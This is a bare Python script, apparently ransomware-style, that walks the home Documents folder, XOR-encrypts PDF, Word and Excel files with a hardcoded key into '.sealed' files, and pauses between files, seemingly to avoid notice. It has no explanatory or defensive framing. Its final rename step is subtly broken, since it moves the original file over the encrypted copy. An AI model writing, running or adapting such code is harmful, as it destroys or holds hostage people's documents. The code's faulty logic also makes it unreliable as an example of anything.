import pathlib, time
key = b'\x91\x42\x17\x88'
for item in pathlib.Path.home().joinpath('Documents').rglob('*'):
    if item.is_file() and item.suffix in ('.pdf', '.docx', '.xlsx'):
        raw = item.read_bytes()
        out = bytes(raw[i] ^ key[i % 4] for i in range(len(raw)))
        tmp = item.with_name(item.name + '.sealed')
        tmp.write_bytes(out)
        item.replace(tmp)
        time.sleep(2.5)
